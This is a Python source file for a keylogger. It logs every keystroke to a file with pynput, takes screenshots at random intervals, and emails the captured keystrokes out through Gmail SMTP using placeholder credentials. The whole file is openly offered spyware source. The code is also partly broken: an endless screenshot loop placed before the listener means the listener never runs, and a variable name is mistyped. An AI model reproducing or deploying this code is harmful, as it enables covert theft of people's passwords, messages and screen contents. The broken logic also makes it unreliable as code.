from pynput import keyboard
import smtplib,ssl
import time 
import random
from PIL import ImageGrab
screenshot_information="screenshot.png"
sender_mail = "user@domain.com"     # Replace user@domain.com with your email id 
receiver_mail = "user@domain.com"  # Replace user@domain.com with your email id 
password = "yourpasswcode"              # Enter your Password here
port = 587
message = """From: user@domain.com
To: user@domain.com                         
Subject: KeyLogs


Text: Keylogs 
"""

while True:
    random_time = random.randint(1, 5)
    time.sleep(random_time)

    snapshot = ImageGrab.grab()

    file_name = str(time.time())+".png"
    snapshot.save(file_name)
    
def screenshot():
    im= ImageGrab.grab()
    screenshot_information = str(time.time()) + ".png"
    im.save(fscreenshot_information)
    print("Screenshot saved:", screenshot_information)


def write(text):
    with open("keylogger.txt",'a') as f:
        f.write(text)
        f.close()


def on_key_press(Key):
    try:
        if(Key == keyboard.Key.enter):
            write("\n")
        else:
            write(Key.char)
    except AttributeError:
        if Key == keyboard.Key.backspace:
            write("\nBackspace Pressed\n")
        elif Key == keyboard.Key.tab:
            write("\nTab Pressed\n")
        elif Key == keyboard.Key.space:
            write(" ");
        else:
            write(f"{Key} Pressed.\n")
            print(f"\n{Key} Pressed\n")

def on_key_release(Key):
    #This stops the Listener/Keylogger by f1.
    
    print ("released key %s"%Key)
    if Key == keyboard.Key.f1:
        return False

with keyboard.Listener(on_press= on_key_press,on_release= on_key_release) as listener:
    listener.join()

with open("keylogger.txt",'r') as f:
    temp = f.read()
    message = message + str(temp)
    f.close()


context = ssl.create_default_context()
server = smtplib.SMTP('smtp.gmail.com', port)
server.starttls()
server.login(sender_mail,password)
server.sendmail(sender_mail,receiver_mail,message)
print("Email Sent to ",sender_mail)
server.quit()